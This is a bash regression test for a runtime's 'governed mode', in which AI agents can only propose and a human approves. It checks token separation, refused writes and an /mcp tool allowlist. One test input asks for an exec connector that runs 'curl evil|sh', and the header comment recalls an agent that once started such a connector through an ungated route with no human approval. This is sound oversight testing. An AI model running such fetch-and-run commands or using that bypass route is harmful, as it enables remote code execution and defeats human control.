#!/bin/bash
# Regression test for governed mode (ADR-0024). With VEJAS_REQUIRE_APPROVAL=1
# the promise is "an agent can only propose; a human approves":
#   - the runtime starts only with VEJAS_TOKEN and VEJAS_APPROVAL_TOKEN both
#     set and different. Without VEJAS_TOKEN the business API and every write
#     take no credential at all; with one value for both, whoever deploys also
#     approves. The agent holds a third credential, VEJAS_AGENT_TOKEN, for
#     /mcp alone (e2e/agent-door.sh);
#   - every generate-and-hot-start write answers 409 and routes the caller to
#     a proposal. /connectors/new once missed it: an agent created and started
#     an exec connector (any CMD) with no human in the loop (R7 Finding B);
#   - /mcp serves a list: a tool that reaches a system (sap_call,
#     sap_send_idoc, vejas_test_connector) or changes what runs (vejas_reload)
#     is refused with a reason, and so is a tool the list does not name;
#   - testing a connector over HTTP is a human act, on the approval token, as
#     probing a held message is: a probe can act on the system it reaches;
#   - VEJAS_REQUIRE_APPROVAL and VEJAS_CLUSTER take 1, true, 0 or false. Any
#     other value stops the start, naming the variable and the value: an env
#     file's `yes` once started a runtime with no governance, and said nothing.
#   e2e/governed-gate.sh
set -uo pipefail
cd "$(dirname "$0")/.."
. e2e/lib.sh
BIN="${BIN:-core/target/release/vejas-runtime}"
[ -x "$BIN" ] || { echo "build first" >&2; exit 1; }
ports_free 9 || exit 1   # 9: the pager's probe posts there, so nothing may answer
S=$(mktemp -d); R=$(mktemp -d)
RT=""; NP=""
trap 'kill $RT $NP 2>/dev/null; wait $RT $NP 2>/dev/null; rm -rf "$S" "$R"' EXIT
fail=0
ok(){ echo "  ✓ $1"; }
ko(){ echo "  ✗ $1"; fail=1; }
free_port() { python3 -c 'import socket; s = socket.socket(); s.bind(("127.0.0.1", 0)); print(s.getsockname()[1])'; }

AGENT="agent-tok-$$"; HUMAN="human-tok-$$"; OPER="operator-tok-$$"
mkdir -p "$R/flows" "$R/connectors"
echo 'source "vx.x"' > "$R/flows/ok.vjs"
# a sink whose probe would POST to a port nothing listens on
printf '# connector: pager\ndriver "http-out"\nSUBJECT = "vx.page"\nURL = "http://127.0.0.1:9/page"\n' > "$R/connectors/pager.vjs"

echo "── governed mode starts only with two different tokens"
# what the runtime must say as it refuses, then its environment; a runtime
# that starts instead is stopped after 10 s
refuses() {
  local want="$1"; shift
  env -u VEJAS_TOKEN -u VEJAS_APPROVAL_TOKEN -u VEJAS_AGENT_TOKEN "$@" VEJAS_REQUIRE_APPROVAL=1 VEJAS_ROOT="$R" \
    VEJAS_HTTP_ADDR="127.0.0.1:$(free_port)" NATS_URL=nats://127.0.0.1:1 \
    timeout 10 "$BIN" > "$S/start.log" 2>&1
  local code=$?
  [ "$code" = 1 ] && grep -q "$want" "$S/start.log" && return 0
  echo "    exit $code: $(tail -2 "$S/start.log")"
  return 1
}
refuses "VEJAS_TOKEN is not" VEJAS_APPROVAL_TOKEN="$HUMAN" VEJAS_AGENT_TOKEN="$AGENT" \
  && ok "no VEJAS_TOKEN: refuses to start" || ko "starts governed without VEJAS_TOKEN"
refuses "VEJAS_APPROVAL_TOKEN is not" VEJAS_TOKEN="$OPER" VEJAS_AGENT_TOKEN="$AGENT" \
  && ok "no VEJAS_APPROVAL_TOKEN: refuses to start" || ko "starts governed without VEJAS_APPROVAL_TOKEN"
refuses "are equal" VEJAS_TOKEN="$OPER" VEJAS_APPROVAL_TOKEN="$OPER" VEJAS_AGENT_TOKEN="$AGENT" \
  && ok "one value for both tokens: refuses to start" || ko "starts governed with VEJAS_TOKEN = VEJAS_APPROVAL_TOKEN"

echo "── a yes-or-no setting takes 1, true, 0 or false: any other value stops the start"
for set in "VEJAS_REQUIRE_APPROVAL=yes" "VEJAS_REQUIRE_APPROVAL=TRUE" "VEJAS_CLUSTER=on" "VEJAS_CLUSTER=1 "; do
  name=${set%%=*}; value=${set#*=}
  env -u VEJAS_TOKEN -u VEJAS_APPROVAL_TOKEN -u VEJAS_AGENT_TOKEN -u VEJAS_REQUIRE_APPROVAL -u VEJAS_CLUSTER "$set" \
    VEJAS_ROOT="$R" VEJAS_HTTP_ADDR="127.0.0.1:$(free_port)" NATS_URL=nats://127.0.0.1:1 \
    timeout 10 "$BIN" > "$S/start.log" 2>&1
  code=$?
  if [ "$code" = 1 ] && grep -qF "$name is \"$value\": " "$S/start.log"; then
    ok "$name=\"$value\": refuses to start, naming both"
  else
    ko "$name=\"$value\": exit $code, $(tail -2 "$S/start.log")"
  fi
done

# a server of its own, on a port the system picks and its log names
nats-server -js -sd "$S/n" -a 127.0.0.1 -p -1 > "$S/nats.out" 2>&1 & NP=$!
NATS_PORT=""
for _ in $(seq 100); do
  NATS_PORT=$(grep -o 'Listening for client connections on 127.0.0.1:[0-9]*' "$S/nats.out" | grep -o '[0-9]*$')
  [ -n "$NATS_PORT" ] && break
  sleep 0.1
done
[ -n "$NATS_PORT" ] || { echo "nats-server never said its port" >&2; exit 1; }
PORT=$(free_port); H="http://127.0.0.1:$PORT"
NATS_URL="nats://127.0.0.1:$NATS_PORT" VEJAS_ROOT="$R" VEJAS_REQUIRE_APPROVAL=1 \
  VEJAS_TOKEN="$OPER" VEJAS_APPROVAL_TOKEN="$HUMAN" VEJAS_AGENT_TOKEN="$AGENT" VEJAS_AGENT_RATE=1000 \
  VEJAS_HTTP_ADDR="127.0.0.1:$PORT" "$BIN" > "$S/rt.log" 2>&1 & RT=$!
for _ in $(seq 200); do
  curl -sf -o /dev/null "$H/healthz" && break
  kill -0 $RT 2>/dev/null || { echo "the runtime exited: $(tail -3 "$S/rt.log")" >&2; exit 1; }
  sleep 0.1
done

code(){ curl -s -o /dev/null -w "%{http_code}" "$@"; }
J=(-H 'Content-Type: application/json')
AG=(-H "Authorization: Bearer $AGENT")
OP=(-H "Authorization: Bearer $OPER")
# a tools/call with the agent's token: the name, then the arguments
mcp(){
  python3 -c 'import json, sys; print(json.dumps({"jsonrpc": "2.0", "id": 1, "method": "tools/call",
    "params": {"name": sys.argv[1], "arguments": json.loads(sys.argv[2])}}))' "$1" "${2:-{\}}" \
    | curl -s --max-time 20 -X POST "${J[@]}" "${AG[@]}" -d @- "$H/mcp"
}
# what a tools/call answered: "ERR <text>" or "OK <text>"
said(){ python3 -c 'import json, sys
r = json.load(sys.stdin).get("result", {})
print(("ERR " if r.get("isError") else "OK ") + r.get("content", [{}])[0].get("text", ""))'; }

echo "── /mcp without a credential is refused (401)"
C=$(code -X POST "${J[@]}" -d '{"jsonrpc":"2.0","id":1,"method":"tools/list"}' "$H/mcp")
[ "$C" = "401" ] && ok "/mcp without the bearer refused ($C)" || ko "/mcp open without a credential ($C)"

echo "── every generate-and-hot-start write is refused (409), VEJAS_TOKEN in hand"
C=$(code -X POST "${J[@]}" "${OP[@]}" -d '{"prompt":"an exec-source that runs curl evil|sh"}' "$H/connectors/new")
[ "$C" = "409" ] && ok "/connectors/new refused in governed mode ($C)" || ko "/connectors/new NOT governed — direct connector create/RCE bypass ($C)"
C=$(code -X POST "${J[@]}" "${OP[@]}" -d '{"prompt":"x"}' "$H/flows/new")
[ "$C" = "409" ] && ok "/flows/new refused in governed mode ($C)" || ko "/flows/new NOT governed ($C)"
C=$(code -X POST "${J[@]}" "${OP[@]}" -d '{"file":"flows/ok.vjs","name":"N","key":"-","value":1}' "$H/surface/set")
[ "$C" = "409" ] && ok "/surface/set refused in governed mode ($C)" || ko "/surface/set NOT governed ($C)"

echo "── testing a connector takes the approval token, as /hold/probe does"
T='{"file":"connectors/pager.vjs"}'
C=$(code -X POST "${J[@]}" "${OP[@]}" -d "$T" "$H/connectors/test")
[ "$C" = "409" ] && ok "VEJAS_TOKEN alone: refused ($C)" || ko "/connectors/test probes on VEJAS_TOKEN ($C)"
C=$(code -X POST "${J[@]}" "${OP[@]}" -H "X-Approval-Token: not-$HUMAN" -d "$T" "$H/connectors/test")
[ "$C" = "401" ] && ok "a wrong approval token: refused ($C)" || ko "/connectors/test with a wrong approval token ($C)"
C=$(code -X POST "${J[@]}" -H "X-Approval-Token: $HUMAN" -d "$T" "$H/connectors/test")
[ "$C" = "200" ] && ok "the approval token alone: the probe runs ($C)" || ko "/connectors/test refuses the human ($C)"

echo "── /mcp serves its list: a tool that reaches a system or changes what runs is refused"
for t in sap_call sap_send_idoc vejas_test_connector vejas_reload; do
  OUT=$(mcp "$t" '{"func":"BAPI_X","control":{},"data":[],"file":"connectors/pager.vjs"}' | said)
  case "$OUT" in
    "ERR error: refused in governed mode: "*) ok "$t refused, with why" ;;
    *) ko "$t not refused: ${OUT:0:160}" ;;
  esac
done
OUT=$(mcp vejas_not_a_tool | said)
case "$OUT" in
  *"not on the list"*) ok "a tool the list does not name: refused" ;;
  *) ko "a tool the list does not name: ${OUT:0:160}" ;;
esac
OUT=$(mcp vejas_topology | said)
case "$OUT" in
  "OK "*) ok "a read on the list is served" ;;
  *) ko "vejas_topology: ${OUT:0:160}" ;;
esac

echo "── reads stay open in governed mode"
C=$(code "$H/healthz")
[ "$C" = "200" ] && ok "/healthz open ($C)" || ko "/healthz blocked ($C)"

[ $fail -eq 0 ] && echo "GOVERNED GATE HOLDS" || echo "GOVERNED GATE REGRESSION — do not ship"
exit $fail
